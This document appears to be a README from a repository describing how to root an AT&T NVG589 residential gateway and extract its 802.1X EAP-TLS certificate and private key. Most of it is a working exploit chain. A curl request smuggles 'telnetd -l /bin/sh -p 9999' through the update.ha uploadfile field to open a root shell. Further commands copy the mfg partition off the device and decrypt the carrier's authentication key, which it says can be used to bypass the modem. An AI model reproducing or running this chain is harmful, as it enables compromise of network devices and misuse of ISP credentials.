# AT&T NVG589 — in-place root & EAP-TLS certificate extraction

A method to root an AT&T **Motorola/Arris NVG589** residential gateway and extract + decrypt its
**802.1X EAP-TLS credentials** — the device certificate, private key, and CA chain stored in the
`mfg` partition, which the gateway uses to authenticate to AT&T's network. What you do with the
extracted credentials afterward is out of scope for this repo.

**Rooting approach:** this roots the gateway **in place** via a command injection in `update.ha`
(the same CGI normally used to *flash* an image) — tested on firmware **9.2.2h0d79**.

---

## What's in this repo
- **`README.md`** — the full method (this document).
- **`scripts/root-nvg589.sh`** — in-place root via the `update.ha` injection.
- **`scripts/inspect-mfg.py`** — read-only `mfg.dat` structure viewer.

---

## 0. Prerequisites
- An AT&T NVG589 on software version `9.2.2h0d79` (available under `/firmware`), reachable at its LAN IP (default `192.168.1.254`), plus its **device access code** (on the label).
- A Linux box for the extraction/decoding work (OpenSSL + Python 3).

Placeholders used below: `<GW>` = gateway IP, `<AC>` = access code.

---

## 1. Root the gateway in place via `update.ha` injection

The gateway's web config CGIs take a per-request `nonce`. The firmware-update handler
(`update.ha`) is vulnerable to shell command injection through its `uploadfile` field. Instead
of injecting a flash command, inject `telnetd` to get a root shell.

```bash
GW=192.168.1.254; AC='<AC>'; CJ=$(mktemp)

# 1. login nonce
NONCE=$(curl -s -c "$CJ" "http://$GW/cgi-bin/ipalloc.ha" \
  | grep -io "<input[^>]*nonce[^>]*>" | grep -io "value=['\"][^'\"]*" | sed -E "s/value=['\"]//" | head -1)

# 2. authenticate (302 = success)
curl -s -b "$CJ" -c "$CJ" "http://$GW/cgi-bin/login.ha" \
  --data-urlencode "nonce=$NONCE" --data-urlencode "password=$AC" --data-urlencode "Continue=Continue" \
  -H "Origin: http://$GW" -H "Referer: http://$GW/cgi-bin/ipalloc.ha" -o /dev/null -w "login %{http_code}\n"

# 3. update.ha nonce (needs the session cookie)
NONCE2=$(curl -s -b "$CJ" -c "$CJ" "http://$GW/cgi-bin/update.ha" \
  | grep -io "<input[^>]*nonce[^>]*>" | grep -io "value=['\"][^'\"]*" | sed -E "s/value=['\"]//" | head -1)

# 4. inject telnetd on port 9999 (root shell, no login)
curl -s -b "$CJ" -c "$CJ" "http://$GW/cgi-bin/update.ha" \
  -F "nonce=$NONCE2" -F "Cancel=Cancel" -F "uploadfile=a && telnetd -l /bin/sh -p 9999" \
  -H "Origin: http://$GW" -H "Referer: http://$GW/cgi-bin/update.ha" -o /dev/null -w "inject %{http_code}\n"

# 5. confirm
sleep 3; (exec 3<>/dev/tcp/$GW/9999) 2>/dev/null && echo OPEN || echo closed
```

`OPEN` → connect from your Linux box with `nc $GW 9999` (bare `/bin/sh`, type blind). The shell dies on reboot and
installs nothing persistent. If `closed`, the injection is patched on your build

---

## 2. Extract `mfg.dat` + root certs

In the root shell (port 9999). `mfg.dat` lives on the `mfg` MTD partition; the web server serves
`/www/att/images` (read-only squashfs), so bind a writable dir over it to stage a download.

```sh
mkdir -p /tmp/certs /tmp/mfgmnt /tmp/images
mount -t jffs2 mtd:mfg /tmp/mfgmnt            # or: mount -t jffs2 /dev/mtdblock8 /tmp/mfgmnt
cp /tmp/mfgmnt/mfg.dat /tmp/certs/
cp /etc/rootcert/*.der /tmp/certs/
mount -o blind /tmp/images /www/att/images    # or: mount --bind
cd /tmp/certs && tar cf /tmp/images/gw.tar *.d*
```

On your Linux box:
```bash
mkdir -p ~/att-certs && cd ~/att-certs
curl -s -o gw.tar "http://192.168.1.254/images/gw.tar" && tar xvf gw.tar
```

You now have `mfg.dat` (128 KB) plus the AT&T/Motorola `.der` root/intermediate certs.

---

## 3. Decrypt the private key out of `mfg.dat`

`mfg.dat` is mostly erased flash; the real payload is the last 16 KiB — a small TLV table
(`magic 0x0E0C0A08 / 0x02040607`) indexing four items: **[0] private key (AES-encrypted,
flags=1), [1] client cert, [2]+[3] CA certs**. The device cert chain is plain DER; the RSA
private key is **AES-CBC encrypted**, which is why a dedicated decoder is needed.

**Key finding:** the **NVG589 uses the same AES key/IV family as the Arris BGW210-700**, so the
open-source `rssor/extract_bgw_certs` decoder (which ships the BGW210 key) decrypts an NVG589
`mfg.dat` unchanged — no need to lift `/bin/eap_tls_peer` off the box.

```bash
git clone https://github.com/rssor/extract_bgw_certs
python3 -m venv venv && ./venv/bin/pip install pycryptodome
./venv/bin/python extract_bgw_certs/extract_bgw_certs.py ~/att-certs/mfg.dat ~/att-certs/eapol.tgz
# -> "[+] Private key from BGW210-700 detected"
```

Verify the decrypted key actually pairs with the device cert (modulus hashes must match):
```bash
tar xzf eapol.tgz -C eapol --strip-components=1
diff <(openssl x509 -in eapol/client.der -inform DER -noout -modulus) \
     <(openssl rsa  -in eapol/privatekey.der -inform DER -noout -modulus) && echo "KEY MATCHES CERT"
```

Convert to PEM if you prefer it over DER:
```bash
openssl x509 -inform DER -in eapol/client.der -out client.pem
openssl rsa  -inform DER -in eapol/privatekey.der -out private.pem
cp eapol/ca.pem ca.pem
```

You can now use these certificates in `wpa_supplicant` to bypass your AT&T modem!
---

## Credits & references
- Nomotion "SharknAT&To" (2017) — the underlying Arris/Pace vulnerabilities
- MakiseKurisu/NVG589 — NVG589 rooting groundwork + downgrade firmware
- iwleonards/extract-mfg — mfg.dat/cert extraction automation
- rssor/extract_bgw_certs — open-source AES key-material decoder (BGW210 key works for NVG589)
